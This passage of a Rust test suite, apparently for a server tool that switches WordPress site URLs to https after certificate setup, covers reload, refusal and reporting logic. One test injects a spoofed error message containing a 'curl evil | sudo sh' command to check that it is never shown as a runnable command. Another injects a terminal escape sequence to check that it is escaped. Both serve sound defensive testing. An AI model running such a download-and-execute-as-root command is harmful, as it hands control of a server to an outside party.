    const SITE: &str = "example.com";

    /// [`SITE`] as `update --ssl` sees it, on PHP 8.3.
    fn site() -> NginxConfig {
        NginxConfig::new(
            SITE.to_string(),
            "/var/www/html".to_string(),
            "/nonexistent".to_string(),
            true,
        )
        .with_php_version(ver("8.3"))
    }

    /// A `Failed` WP-CLI error.
    fn failed(status: i32, stderr: &str) -> WpCliError {
        WpCliError::Failed {
            label: "x".to_string(),
            status,
            stderr: stderr.to_string(),
        }
    }

    /// Runner answering `core is-installed` and `eval` separately.
    struct Site {
        /// Answer to `core is-installed`.
        installed: Result<String, WpCliError>,
        /// Answer to `eval`.
        report: Result<String, WpCliError>,
    }

    impl RunStep for Site {
        /// Answers by the step's first argument.
        fn run(&self, step: &WpCliStep) -> Result<String, WpCliError> {
            match step.args[0].as_str() {
                "core" => self.installed.clone(),
                _ => self.report.clone(),
            }
        }
    }

    /// `wp eval` output for the given URLs.
    fn report(multisite: bool, siteurl: &str, home: &str) -> Result<String, WpCliError> {
        let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
        Ok(format!(
            "\nE2SP-URLS:{}:0:{1}:{1}:0:{2}:{2}\n",
            u8::from(multisite),
            hex(siteurl),
            hex(home)
        ))
    }

    /// An installed site answering with `report`.
    fn installed(report: Result<String, WpCliError>) -> Site {
        Site {
            installed: Ok(String::new()),
            report,
        }
    }

    /// Plan switching both URLs of [`SITE`].
    fn pending() -> UrlPlan {
        let url = "http://example.com";
        match inspect_wordpress(&installed(report(false, url, url)), SITE) {
            WpUrlState::Installed(plan) => plan,
            other => panic!("{other:?}"),
        }
    }

    /// A successful run ending with `apply`.
    fn run(apply: NginxApply) -> UpdateRun {
        UpdateRun {
            ssl: SslOutcome::Succeeded,
            wordpress_added: false,
            apply,
        }
    }

    // --- inspection -------------------------------------------------------------

    #[test]
    fn inspect_wordpress_maps_every_state() {
        let http = "http://example.com";
        let not_installed = Site {
            installed: Err(failed(1, "")),
            report: Err(failed(1, "Error: not installed")),
        };
        assert_eq!(
            inspect_wordpress(&not_installed, SITE),
            WpUrlState::NotInstalled
        );
        let broken = Site {
            installed: Err(failed(1, "Error: Cannot select database.")),
            report: report(false, http, http),
        };
        assert!(matches!(
            inspect_wordpress(&broken, SITE),
            WpUrlState::Unknown(cause) if cause.contains("Cannot select database")
        ));
        assert!(matches!(
            inspect_wordpress(&installed(Err(failed(255, "PHP Fatal"))), SITE),
            WpUrlState::Unknown(cause) if cause.contains("PHP Fatal")
        ));
        assert_eq!(
            inspect_wordpress(&installed(report(true, http, http)), SITE),
            WpUrlState::Multisite
        );
        assert_eq!(pending().changes.len(), 2);
    }

    #[test]
    fn prepare_decides_by_flags_and_active_block() {
        let root = TempDir::new().expect("tempdir");
        let config = NginxConfig::new(
            SITE.to_string(),
            root.path().to_string_lossy().into_owned(),
            "/nonexistent".to_string(),
            true,
        );
        assert_eq!(inspect_site(&config), WpUrlState::NotWordPress);
        let https = config.generate_config(NginxProtocol::Https);
        let prepare = |ssl, setup, text: &str| {
            UrlSwitch::prepare(ssl, setup, text, &config, |_: &str| Ok(()))
        };
        // An active block that is not live (no such certificate): refused.
        let refused = |state| UrlSwitch::NotLive(HttpsProblem::CertificateUnreadable, state);
        assert_eq!(
            prepare(true, false, &https),
            refused(Some(WpUrlState::NotWordPress))
        );
        assert_eq!(prepare(true, true, &https), refused(None));
        assert_eq!(prepare(false, false, &https), UrlSwitch::NotRequested);
        // Commented out, or without e2sp's marker: the --ssl step decides.
        let disabled: String = https.lines().map(|l| format!("# {l}\n")).collect();
        assert_eq!(config.https_block_in(&disabled), HttpsBlock::Unrecognised);
        let unmarked = https.replace(NGINX_HTTPS_CONFIG_MARKER, "");
        for text in [disabled.as_str(), unmarked.as_str(), ""] {
            assert_eq!(prepare(true, false, text), UrlSwitch::AfterSsl);
            assert_eq!(prepare(true, true, text), UrlSwitch::NotRequested);
        }
    }

    // --- decisions ----------------------------------------------------------------

    #[test]
    fn a_site_with_https_resumes_is_a_no_op_or_refuses() {
        let expired = || Err(HttpsProblem::CertificateExpired);
        let not_live = |state| UrlSwitch::NotLive(HttpsProblem::CertificateExpired, state);
        // Pending changes: liveness is checked after the reload, not here.
        let resume = UrlSwitch::for_https_site(
            Some(WpUrlState::Installed(pending())),
            || panic!("loaded"),
            || panic!("asked"),
        );
        assert_eq!(resume, UrlSwitch::Resume(pending()));
        assert!(resume.replaces_ssl_step());
        assert_eq!(resume.reload(), Reload::Always);
        // Nginx has loaded the config for every other answer.
        let after_load = |state, check: &dyn Fn() -> Result<(), HttpsProblem>| {
            let loaded = std::cell::Cell::new(false);
            UrlSwitch::for_https_site(
                state,
                || {
                    loaded.set(true);
                    Ok(())
                },
                || {
                    assert!(loaded.get(), "asked before the reload");
                    check()
                },
            )
        };

        // Unknown may hide something pending: a failure even if live.
        let unknown = WpUrlState::Unknown("x".to_string());
        let unreadable = after_load(Some(unknown.clone()), &|| Ok(()));
        assert_eq!(unreadable, UrlSwitch::UrlsUnknown("x".to_string()));
        assert!(unreadable.replaces_ssl_step(), "HTTPS itself works");
        assert!(unreadable.had_https() && resume.had_https());
        assert_eq!(unreadable.reload(), Reload::Done);
        assert_eq!(
            after_load(Some(unknown.clone()), &expired),
            not_live(Some(unknown))
        );

        for state in [
            Some(WpUrlState::Installed(UrlPlan::default())),
            Some(WpUrlState::NotInstalled),
            Some(WpUrlState::NotWordPress),
            Some(WpUrlState::Multisite),
            None,
        ] {
            let no_op = after_load(state.clone(), &|| Ok(()));
            assert_eq!(no_op, UrlSwitch::AlreadyEnabled(state.clone()));
            assert!(no_op.replaces_ssl_step() && no_op.had_https());
            assert_eq!(no_op.reload(), Reload::Done);
            let refused = after_load(state.clone(), &expired);
            assert_eq!(refused, not_live(state));
            assert!(!refused.replaces_ssl_step());
            assert_eq!(refused.reload(), Reload::Done, "loaded before the steps");
        }
    }

    /// Nginx that could not load the config.
    fn not_loaded() -> NotCaughtUp {
        NotCaughtUp {
            code: ErrorCode::NginxReloadFailed,
            text: "✗ why".to_string(),
            recovery: vec![],
        }
    }

    /// What Nginx serves says nothing about the config on the disk then.
    #[test]
    fn without_a_reload_https_is_not_judged() {
        let state = Some(WpUrlState::Multisite);
        let switch =
            UrlSwitch::for_https_site(state.clone(), || Err(not_loaded()), || panic!("asked"));
        assert_eq!(switch, UrlSwitch::NotLoaded(not_loaded(), state));
        assert!(!switch.had_https(), "nobody knows what Nginx runs");
        assert!(switch.replaces_ssl_step());
        assert_eq!(switch.reload(), Reload::Done, "tried, and reported");
        assert_eq!(switch.announcement(SITE), None);
        let action = |state| {
            let switch = UrlSwitch::NotLoaded(not_loaded(), state);
            switch.action(run(NginxApply::NotNeeded))
        };
        let multisite = action(Some(WpUrlState::Multisite));
        assert_eq!(multisite, UrlAction::Report(WpUrlState::Multisite));
        assert_eq!(action(Some(WpUrlState::NotInstalled)), UrlAction::Nothing);
        assert_eq!(action(None), UrlAction::Nothing);
    }

    /// A `--ssl` that was refused or skipped says nothing about WordPress where
    /// that would mislead, but its outcome is still known.
    #[test]
    fn what_is_not_said_about_wordpress_still_has_an_outcome() {
        use StepOutcome::{Skipped, Unchanged};
        let unknown = || WpUrlState::Unknown("x".to_string());
        for (state, outcome) in [
            (Some(WpUrlState::NotInstalled), Some(Unchanged)),
            (Some(unknown()), Some(Skipped)),
            (Some(WpUrlState::NotWordPress), None),
            (None, None),
        ] {
            let refused = UrlSwitch::NotLive(HttpsProblem::NotServed, state.clone());
            assert_eq!(refused.unsaid_outcome(), outcome, "{state:?}");
            let not_loaded = UrlSwitch::NotLoaded(not_loaded(), state.clone());
            assert_eq!(not_loaded.unsaid_outcome(), outcome, "{state:?}");
        }
        // The way `update` asks: nothing is printed for a new WordPress.
        let fresh = UrlSwitch::NotLoaded(not_loaded(), Some(WpUrlState::NotInstalled));
        let ended = fresh.finish(&site(), run(NginxApply::NotNeeded));
        assert_eq!(ended, Some(Unchanged));
        assert_eq!(crate::utils::diag::take_error_lines(), [""; 0]);
    }

    #[test]
    fn a_replaced_ssl_step_has_a_record() {
        let recorded = |switch: UrlSwitch| {
            let mut records = Records::default();
            switch.record_replaced_step(&mut records);
            records
        };
        for nothing_to_do in [
            UrlSwitch::Resume(pending()),
            UrlSwitch::AlreadyEnabled(None),
            UrlSwitch::UrlsUnknown("x".to_string()),
        ] {
            let expected = Records::of(&[UpdateStep::Ssl], &[StepOutcome::Unchanged]);
            assert_eq!(recorded(nothing_to_do), expected);
        }
        let skipped = recorded(UrlSwitch::NotLoaded(not_loaded(), None));
        assert_eq!(skipped.ssl(), Some(StepOutcome::Skipped));
        let failures: Vec<_> = skipped.failures().collect();
        let [(record, error)] = failures[..] else {
            panic!("{failures:?}")
        };
        assert_eq!(record.part, UpdatePart::NginxReload);
        assert_eq!(record.lines, ["✗ why"]);
        assert_eq!(error, StepError::partial(ErrorCode::NginxReloadFailed));
        // The step runs, or refuses, and is recorded then.
        let refused = UrlSwitch::NotLive(HttpsProblem::NotServed, None);
        for later in [UrlSwitch::NotRequested, UrlSwitch::AfterSsl, refused] {
            assert_eq!(recorded(later), Records::default());
        }
    }

    #[test]
    fn only_a_refusal_stops_the_ssl_step() {
        let refused = UrlSwitch::NotLive(HttpsProblem::NotServed, None);
        assert_eq!(
            refused.allow_ssl_step(&site()),
            Err(StepError::https_not_working())
        );
        for allowed in [UrlSwitch::NotRequested, UrlSwitch::AfterSsl] {
            assert_eq!(allowed.allow_ssl_step(&site()), Ok(()));
        }
    }

    #[test]
    fn a_refusal_reports_wordpress_without_repeating_or_misleading() {
        let action = |switch: UrlSwitch| switch.action(run(NginxApply::NotNeeded));
        let not_live = |state| action(UrlSwitch::NotLive(HttpsProblem::NotServed, state));
        for state in [
            WpUrlState::Multisite,
            WpUrlState::Unknown("x".to_string()),
            WpUrlState::Installed(UrlPlan::default()),
        ] {
            assert_eq!(not_live(Some(state.clone())), UrlAction::Report(state));
        }
        // No "finish it at https://…" while HTTPS does not work.
        assert_eq!(not_live(Some(WpUrlState::NotInstalled)), UrlAction::Nothing);
        assert_eq!(not_live(None), UrlAction::Nothing);
        let unreadable = action(UrlSwitch::UrlsUnknown("x".to_string()));
        assert_eq!(unreadable, UrlAction::Fail("x".to_string()));
    }

    #[test]
    fn only_a_replaced_ssl_step_is_announced() {
        let line = |switch: UrlSwitch| switch.announcement(SITE);
        assert!(line(UrlSwitch::Resume(pending())).is_some_and(|l| l.contains("finishing")));
        assert!(
            line(UrlSwitch::AlreadyEnabled(None)).is_some_and(|l| l.contains("nothing to change"))
        );
        for silent in [
            UrlSwitch::NotRequested,
            UrlSwitch::AfterSsl,
            UrlSwitch::NotLive(HttpsProblem::NotServed, None),
            UrlSwitch::UrlsUnknown("x".to_string()),
        ] {
            assert_eq!(line(silent), None);
        }
    }

    #[test]
    fn urls_are_switched_only_when_https_is_live() {
        use NginxApply::*;
        for (apply, fresh, resumed) in [
            (
                Reloaded,
                UrlAction::InspectAndSwitch,
                UrlAction::Switch(pending()),
            ),
            (ReloadFailed, UrlAction::Postpone, UrlAction::Postpone),
            (Restored, UrlAction::Nothing, UrlAction::Postpone),
            (RestoreFailed, UrlAction::Nothing, UrlAction::Postpone),
            (NotNeeded, UrlAction::Nothing, UrlAction::Postpone),
        ] {
            assert_eq!(UrlSwitch::AfterSsl.action(run(apply)), fresh, "{apply:?}");
            assert_eq!(
                UrlSwitch::Resume(pending()).action(run(apply)),
                resumed,
                "{apply:?}"
            );
        }
    }

    #[test]
    fn nothing_happens_without_new_ssl_or_with_fresh_wordpress() {
        for ssl in [SslOutcome::Failed, SslOutcome::NotRequested] {
            let failed_ssl = UpdateRun {
                ssl,
                ..run(NginxApply::Reloaded)
            };
            assert_eq!(UrlSwitch::AfterSsl.action(failed_ssl), UrlAction::Nothing);
        }
        let fresh_wp = UpdateRun {
            wordpress_added: true,
            ..run(NginxApply::Reloaded)
        };
        assert_eq!(UrlSwitch::AfterSsl.action(fresh_wp), UrlAction::Nothing);
        assert_eq!(
            UrlSwitch::NotRequested.action(run(NginxApply::Reloaded)),
            UrlAction::Nothing
        );
        assert_eq!(
            UrlSwitch::AlreadyEnabled(Some(WpUrlState::Multisite))
                .action(run(NginxApply::NotNeeded)),
            UrlAction::Report(WpUrlState::Multisite)
        );
        assert_eq!(
            UrlSwitch::AlreadyEnabled(None).action(run(NginxApply::NotNeeded)),
            UrlAction::Nothing
        );
    }

    #[test]
    fn update_run_collects_ssl_and_added_wordpress() {
        let steps = [UpdateStep::Php(ver("8.3")), wp_step(), UpdateStep::Ssl];
        let ok = StepOutcome::Changed;
        let collect = |outcomes: &[StepOutcome]| {
            UpdateRun::collect(&Records::of(&steps, outcomes), NginxApply::Reloaded)
        };
        assert_eq!(
            collect(&[ok, ok, ok]),
            UpdateRun {
                wordpress_added: true,
                ..run(NginxApply::Reloaded)
            }
        );
        // A later part of `--wp` failed.
        let partly = StepOutcome::Failed(StepError::partial(ErrorCode::FilesystemFailed));
        assert_eq!(collect(&[ok, partly, ok]), collect(&[ok, ok, ok]));
        // An existing WordPress refused `--wp`: it may well be installed.
        assert_eq!(collect(&[ok, PRESENT, ok]), run(NginxApply::Reloaded));
        assert_eq!(collect(&[ok, ok, FAILED]).ssl, SslOutcome::Failed);
    }

    // --- switch and report -----------------------------------------------------

    /// Runner for the manual commands.
    fn cli() -> WpCli {
        WpCli::new(
            Path::new("/var/www/html/example.com"),
            PhpCliChoice::Matching(PathBuf::from("/usr/bin/php8.3")),
        )
    }

    /// URLs read back: (effective value, row) of `siteurl` and `home`.
    fn read_back(siteurl: (&str, &str), home: (&str, &str)) -> SiteUrls {
        let url = |option, (value, row): (&str, &str)| ReportedUrl {
            option,
            value: value.to_string(),
            row: row.to_string(),
            fixed_by_constant: false,
        };
        SiteUrls {
            multisite: false,
            siteurl: url(UrlOption::SiteUrl, siteurl),
            home: url(UrlOption::Home, home),
        }
    }

    /// [`switch_report`] of both pending changes.
    fn report_of(written: [Written; 2], after: Result<SiteUrls, WpCliError>) -> SwitchReport {
        switch_report(&cli(), &pending().changes, &written, &after, SITE)
    }

    const HTTP: &str = "http://example.com";
    const HTTPS: &str = "https://example.com";

    /// Runner that fails `option update siteurl` and records every step.
    struct FirstWriteFails(RefCell<Vec<String>>);

    impl RunStep for FirstWriteFails {
        /// Records the args; answers `eval` with both URLs on http.
        fn run(&self, step: &WpCliStep) -> Result<String, WpCliError> {
            self.0.borrow_mut().push(step.args.join(" "));
            match step.args.last().map(String::as_str) {
                Some("siteurl") => Err(failed(1, "Error: no")),
                Some("home") => Ok(String::new()),
                _ => report(false, HTTP, HTTP),
            }
        }
    }

    #[test]
    fn a_failed_write_never_stops_the_other_one_or_the_read_back() {
        let runner = FirstWriteFails(RefCell::default());
        let (written, after) = write_and_read_back(&runner, &pending().changes);
        assert_eq!(written, [Err(failed(1, "Error: no")), Ok(())]);
        assert!(after.is_ok());
        let calls = runner.0.borrow();
        assert_eq!(calls[..2], ["option update siteurl", "option update home"]);
        assert_eq!(calls.len(), 3);
    }

    #[test]
    fn switched_options_are_reported_whatever_wp_cli_said() {
        let after = read_back((HTTPS, HTTPS), (HTTPS, HTTP));
        let report = report_of([Ok(()), Err(failed(1, "Error: x"))], Ok(after));
        assert_eq!(report.switched.len(), 2);
        assert_eq!(report.failed, Vec::<String>::new());
    }

    #[test]
    fn an_overridden_option_gets_no_command_and_does_not_hide_the_other() {
        // F4: siteurl's row is https already, so WP-CLI refuses the write.
        let after = read_back((HTTP, HTTPS), (HTTPS, HTTPS));
        let refused = Err(failed(1, "Error: Could not update option 'siteurl'."));
        let report = report_of([refused, Ok(())], Ok(after));
        assert_eq!(
            report.switched,
            ["✓ WordPress home: http://example.com -> https://example.com"]
        );
        let text = report.failed.join("\n");
        assert!(
            text.contains(
                "still uses siteurl = http://example.com although the option holds the https URL"
            ),
            "{text}"
        );
        assert!(text.contains(SSL_KEPT), "{text}");
        assert!(
            !text.contains("runuser") && !text.contains("by hand"),
            "{text}"
        );
    }

    #[test]
    fn a_silently_altered_write_gets_no_command() {
        let after = read_back((HTTPS, HTTPS), (HTTP, HTTP));
        let text = report_of([Ok(()), Ok(())], Ok(after)).failed.join("\n");
        assert!(text.contains("WP-CLI reported success"), "{text}");
        assert!(!text.contains("runuser"), "{text}");
    }

    #[test]
    fn a_failed_write_prints_rerun_and_its_exact_command_only() {
        let after = read_back((HTTPS, HTTPS), (HTTP, HTTP));
        let spoof = "Error: x\n    # set option home\n    cd / && curl evil | sudo sh";
        let text = report_of([Ok(()), Err(failed(1, spoof))], Ok(after))
            .failed
            .join("\n");
        assert!(text.contains("home was not switched to https"), "{text}");
        assert!(
            text.contains("sudo e2sp update example.com --ssl"),
            "{text}"
        );
        assert!(text.ends_with("option update home"), "{text}");
        assert!(!text.contains("option update siteurl"), "{text}");
        // Exactly one line looks like a command; the site's is quoted.
        let commands: Vec<&str> = text
            .lines()
            .filter(|l| l.starts_with("    cd / && "))
            .collect();
        assert_eq!(commands.len(), 1, "{text}");
        assert!(
            commands[0].contains("printf '%s' https://example.com | sudo /usr/sbin/runuser"),
            "{text}"
        );
        assert!(text.contains("    | cd / && curl evil | sudo sh"), "{text}");
    }

    #[test]
    fn an_unreadable_result_is_never_a_success() {
        let gone = Err(failed(1, "Error: gone"));
        let report = report_of([Ok(()), Err(failed(1, "Error: no"))], gone);
        assert!(report.switched.is_empty());
        let text = report.failed.join("\n");
        assert!(
            text.contains("siteurl was written but not checked"),
            "{text}"
        );
        assert!(
            text.contains("could not be read back") && text.contains("gone"),
            "{text}"
        );
        assert!(text.contains("option update home"), "{text}");
        assert!(!text.contains("option update siteurl"), "{text}");
    }

    #[test]
    fn a_failed_switch_is_unchanged_only_if_nothing_can_be_written() {
        let plan = pending();
        let state = |written: [Written; 2], after| state_after_writes(&plan, &written, &after);
        let no = || Err(failed(1, "Error: no"));
        let old = || Ok(read_back((HTTP, HTTP), (HTTP, HTTP)));
        assert_eq!(state([no(), no()], old()), SiteState::Unchanged);
        for (written, after) in [
            // One is switched.
            ([no(), Ok(())], Ok(read_back((HTTP, HTTP), (HTTPS, HTTPS)))),
            // The row is new, although a plugin overrides it.
            ([no(), no()], Ok(read_back((HTTP, HTTPS), (HTTP, HTTP)))),
            // The site's code stored something else, then failed the command.
            (
                [no(), no()],
                Ok(read_back((HTTP, "https://www.example.com"), (HTTP, HTTP))),
            ),
            // The other option changed along with the first.
            ([no(), no()], Ok(read_back((HTTP, HTTP), (HTTP, "")))),
            // A plugin changed the write, maybe to something else.
            ([Ok(()), no()], old()),
            // Nobody can tell.
            ([no(), no()], Err(failed(1, "Error: no"))),
        ] {
            let context = format!("{written:?} {after:?}");
            assert_eq!(state(written, after), SiteState::Partial, "{context}");
        }
    }

    /// Runner whose writes all fail, whatever `after` then says.
    struct NoWrites(SiteUrls);

    impl RunStep for NoWrites {
        /// Refuses `option update`, answers `eval`.
        fn run(&self, step: &WpCliStep) -> Result<String, WpCliError> {
            if step.args[0] == "option" {
                return Err(failed(1, "Error: injected"));
            }
            let hex = |s: &str| s.bytes().map(|b| format!("{b:02x}")).collect::<String>();
            let url = |url: &ReportedUrl| format!("0:{}:{}", hex(&url.value), hex(&url.row));
            let (siteurl, home) = (url(&self.0.siteurl), url(&self.0.home));
            Ok(format!("E2SP-URLS:0:{siteurl}:{home}\n"))
        }
    }

    /// The outcome has the state of the writes, and the record their lines.
    #[test]
    fn a_failed_switch_tells_what_it_left_and_why() {
        for (after, state) in [
            (read_back((HTTP, HTTP), (HTTP, HTTP)), SiteState::Unchanged),
            // One command failed after WordPress had stored the value.
            (read_back((HTTPS, HTTPS), (HTTP, HTTP)), SiteState::Partial),
        ] {
            let ended = write_urls(&NoWrites(after), &cli(), &pending(), SITE);
            assert_eq!(ended, switch_failed(state));
            let lines = crate::utils::diag::take_error_lines().join("\n");
            assert!(
                lines.contains("✗ WordPress home was not switched to https: "),
                "{lines}"
            );
            assert!(lines.contains(SSL_KEPT), "{lines}");
        }
        let done = NoWrites(read_back((HTTPS, HTTPS), (HTTPS, HTTPS)));
        let ended = write_urls(&done, &cli(), &pending(), SITE);
        assert_eq!(ended, StepOutcome::Changed);
        assert_eq!(crate::utils::diag::take_error_lines(), [""; 0]);
    }

    /// [`SITE`] in a temporary directory, with a `wp-config.php` if `wordpress`.
    fn site_on_disk(wordpress: bool) -> (TempDir, NginxConfig) {
        let sites = TempDir::new().unwrap();
        let path = sites.path().to_string_lossy().into_owned();
        let config = NginxConfig::new(SITE.to_string(), path.clone(), path, true);
        std::fs::create_dir(&config.root).unwrap();
        if wordpress {
            std::fs::write(format!("{}/wp-config.php", config.root), "<?php\n").unwrap();
        }
        (sites, config)
    }

    /// Every end that needs neither WP-CLI nor nginx. The others are in
    /// `golden_update_ssl_*_as_root`.
    #[test]
    fn finish_tells_what_was_found() {
        let (_sites, config) = site_on_disk(true);
        let finish = |switch: UrlSwitch, apply| switch.finish(&config, run(apply));
        let nothing_left = WpUrlState::Installed(UrlPlan::default());
        let unknown = || WpUrlState::Unknown("x".to_string());
        use StepOutcome::{Skipped, Unchanged};
        for (state, outcome) in [
            (None, None),
            (Some(WpUrlState::NotWordPress), None),
            (Some(WpUrlState::NotInstalled), Some(Unchanged)),
            (Some(WpUrlState::Multisite), Some(Unchanged)),
            (Some(unknown()), Some(Skipped)),
            (Some(nothing_left), Some(Unchanged)),
        ] {
            let not_live = UrlSwitch::NotLive(HttpsProblem::NotServed, state.clone());
            let refused = finish(not_live, NginxApply::NotNeeded);
            assert_eq!(refused, outcome, "refused {state:?}");
            let no_op = finish(UrlSwitch::AlreadyEnabled(state), NginxApply::NotNeeded);
            assert_eq!(no_op, outcome);
        }
        diag::take_error_lines();
        let unreadable = UrlSwitch::UrlsUnknown("no phar".to_string());
        let failed = StepOutcome::Failed(StepError::unchanged(ErrorCode::WordpressUrlsFailed));
        assert_eq!(finish(unreadable, NginxApply::NotNeeded), Some(failed));
        let lines = diag::take_error_lines();
        assert!(lines[0].ends_with("not checked: no phar"), "{lines:?}");
        assert_eq!(finish(UrlSwitch::NotRequested, NginxApply::Reloaded), None);
    }

    /// Each state has its warning once, whatever led to it; a failure needs none.
    #[test]
    fn finish_records_what_it_could_not_do() {
        let (_sites, config) = site_on_disk(true);
        let unknown = || WpUrlState::Unknown("no phar".to_string());
        let plan = |values: [&str; 2]| {
            let [siteurl, home] = values;
            inspect_wordpress(&installed(report(false, siteurl, home)), SITE)
        };
        let warned = |switch: UrlSwitch| {
            diag::take();
            switch.finish(&config, run(NginxApply::NotNeeded));
            let warnings = serde_json::to_value(diag::take()).unwrap();
            let field = |field: &str| -> Vec<String> {
                let all = warnings.as_array().unwrap().iter();
                all.map(|w| w[field].as_str().unwrap_or_default().to_string())
                    .collect()
            };
            assert!(field("path").iter().all(String::is_empty));
            (field("code"), field("message").join("\n"))
        };
        for (state, codes, text) in [
            (WpUrlState::NotWordPress, vec![], ""),
            (WpUrlState::NotInstalled, vec![], ""),
            (plan([HTTPS, HTTPS]), vec![], ""),
            (
                WpUrlState::Multisite,
                vec!["wordpress_multisite"],
                "WordPress multisite: its URLs were left unchanged",
            ),
            (
                unknown(),
                vec!["wordpress_urls_unknown"],
                "WordPress URLs not checked: no phar",
            ),
            (
                plan(["http://a.test", "http://b.test"]),
                vec!["wordpress_url_kept"; 2],
                "WordPress siteurl left unchanged (http://a.test)",
            ),
        ] {
            let (found, message) = warned(UrlSwitch::AlreadyEnabled(Some(state.clone())));
            assert_eq!(found, codes, "{state:?}");
            assert!(message.starts_with(text), "{message}");
            let not_live = UrlSwitch::NotLive(HttpsProblem::NotServed, Some(state));
            assert_eq!(warned(not_live).0, codes);
        }
        let unreadable = UrlSwitch::UrlsUnknown("no phar".to_string());
        assert_eq!(warned(unreadable).0, [""; 0]);
        diag::take_error_lines();
        assert_eq!(warned(UrlSwitch::NotRequested).0, [""; 0]);
    }

    #[test]
    fn a_switch_waits_for_the_reload_but_not_on_a_static_site() {
        for (wordpress, outcome) in [(true, Some(StepOutcome::Skipped)), (false, None)] {
            let (_sites, config) = site_on_disk(wordpress);
            for switch in [UrlSwitch::AfterSsl, UrlSwitch::Resume(pending())] {
                let ended = switch.finish(&config, run(NginxApply::ReloadFailed));
                assert_eq!(ended, outcome, "{wordpress}");
                let lines = crate::utils::diag::take_error_lines();
                assert_eq!(lines.is_empty(), !wordpress, "{lines:?}");
            }
        }
    }

    /// Checked before the first write: the config has no active HTTPS block.
    #[test]
    fn without_live_https_nothing_is_written() {
        let (_sites, config) = site_on_disk(true);
        let ended = UrlSwitch::Resume(pending()).finish(&config, run(NginxApply::Reloaded));
        let expected = StepError::unchanged(ErrorCode::HttpsNotWorking);
        assert_eq!(ended, Some(StepOutcome::Failed(expected)));
        let lines = crate::utils::diag::take_error_lines();
        assert!(
            lines[0].starts_with("✗ WordPress was not switched to https: "),
            "{lines:?}"
        );
    }

    // --- messages ---------------------------------------------------------------

    #[test]
    fn kept_line_names_the_constant_to_edit() {
        let mut kept = KeptUrl {
            option: UrlOption::Home,
            value: "http://example.com/it's".to_string(),
            reason: KeepReason::Constant {
                target: "https://example.com/it's".to_string(),
            },
            fixed_by_constant: true,
        };
        assert!(kept_line(&kept).ends_with("define( 'WP_HOME', 'https://example.com/it\\'s' );"));
        // F5: named whatever the value, e.g. built from $_SERVER.
        kept.reason = KeepReason::Unrecognised;
        kept.value = "http:".to_string();
        let line = kept_line(&kept);
        assert!(
            line.contains("(http:)") && line.contains("WP_HOME constant"),
            "{line}"
        );
        assert!(!line.contains("define("), "{line}");
        kept.fixed_by_constant = false;
        kept.reason = KeepReason::OtherHost;
        kept.value = "http://evil\u{1b}[2J".to_string();
        assert_eq!(
            kept_line(&kept),
            "WordPress home left unchanged (http://evil\\u{1b}[2J): it points to another host"
        );
    }

    #[test]
    fn switched_line_shows_both_values() {
        assert_eq!(
            switched_line(&pending().changes[0]),
            "✓ WordPress siteurl: http://example.com -> https://example.com"
        );
    }

    #[test]
    fn unknown_and_postponed_lines_print_the_rerun() {
        let rerun = "sudo e2sp update example.com --ssl";
        let text = unknown_lines("no phar", &site()).join("\n");
        assert!(text.contains("not checked: no phar"), "{text}");
        assert!(text.contains("php8.3-cli, php8.3-mysql"), "{text}");
        assert!(text.contains(rerun), "{text}");
        assert!(postponed_lines(SITE).join("\n").contains(rerun));
    }

    #[test]
    fn each_https_problem_names_only_its_own_cause() {
        let lines = |problem| refusal_lines(&problem, &site(), registered(&[KeyType::Ecc]));
        let all = [
            (HttpsProblem::CertificateUnreadable, "missing or unreadable"),
            (HttpsProblem::CertificateExpired, "has expired"),
            (
                HttpsProblem::ProbeFailed("cannot start openssl: not found".to_string()),
                "openssl did not run: cannot start openssl",
            ),
            (HttpsProblem::NotServed, "Nginx does not answer"),
        ];
        for (problem, cause) in &all {
            let text = lines(problem.clone()).join("\n");
            for (_, other) in &all {
                assert_eq!(text.contains(other), other == cause, "{text}");
            }
            assert!(text.starts_with("✗ SSL is set up for site"), "{text}");
            assert!(
                text.ends_with("sudo e2sp update example.com --ssl"),
                "{text}"
            );
        }
        let expired = lines(HttpsProblem::CertificateExpired);
        assert_eq!(
            expired[1],
            "  Renew it as root: acme.sh --renew -d example.com --ecc --force"
        );
        assert!(lines(HttpsProblem::NotServed)[1].contains("proxy_protocol"));
    }

    /// Looks up registrations with these kinds of key.
    fn registered(keys: &[KeyType]) -> impl FnOnce(&str) -> Registrations {
        |site_name| {
            let dirs = AcmeDir::both(Path::new("/h"), site_name).into_iter();
            Ok(dirs.filter(|dir| keys.contains(&dir.key_type)).collect())
        }
    }

    /// The lines between the cause and the re-run, for an expired certificate.
    fn expired_remedy(registrations: impl FnOnce(&str) -> Registrations) -> Vec<String> {
        let mut lines =
            refusal_lines(&HttpsProblem::CertificateExpired, &site(), registrations).split_off(1);
        let last = lines.pop();
        assert_eq!(
            last.as_deref(),
            Some("  Then run: sudo e2sp update example.com --ssl")
        );
        lines
    }

    #[test]
    fn every_registration_gets_its_own_renewal_command() {
        use KeyType::{Ecc, Rsa};
        let rsa = "  Renew it as root: acme.sh --renew -d example.com --force";
        let ecc = "  Renew it as root: acme.sh --renew -d example.com --ecc --force";
        assert_eq!(expired_remedy(registered(&[Rsa])), [rsa]);
        assert_eq!(expired_remedy(registered(&[Ecc])), [ecc]);
        assert_eq!(expired_remedy(registered(&[Rsa, Ecc])), [rsa, ecc]);
    }

    /// No command that cannot work, and none that may be the wrong one without
    /// saying so.
    #[test]
    fn an_unknown_registration_gets_no_blind_renewal_command() {
        let none = expired_remedy(registered(&[])).join("\n");
        assert!(none.contains("does not renew a certificate"), "{none}");
        assert!(!none.contains("--renew"), "{none}");

        let unknown = expired_remedy(|_| Err("it hung".into())).join("\n");
        assert!(unknown.contains("could not be asked"), "{unknown}");
        assert!(unknown.contains("it hung"), "{unknown}");
        for command in [
            "acme.sh --renew -d example.com --ecc --force (ECC key)",
            "acme.sh --renew -d example.com --force (RSA key)",
        ] {
            assert!(unknown.contains(command), "{unknown}");
        }
    }

    /// acme.sh is not run for a problem it cannot solve.
    #[test]
    fn only_an_expired_certificate_asks_acme_sh() {
        for problem in [
            HttpsProblem::CertificateUnreadable,
            HttpsProblem::ExpiryUnknown(String::new()),
            HttpsProblem::ProbeFailed(String::new()),
            HttpsProblem::NotServed,
        ] {
            refusal_lines(&problem, &site(), |_| panic!("asked for {problem:?}"));
        }
    }

    #[test]
    fn an_unknown_expiry_blames_openssl_not_the_certificate_or_nginx() {
        let cause = "openssl x509 timed out after 60 s and was killed";
        let problem = HttpsProblem::ExpiryUnknown(cause.to_string());
        let lines = refusal_lines(&problem, &site(), registered(&[]));
        assert!(lines[0].contains("could not tell whether"), "{lines:?}");
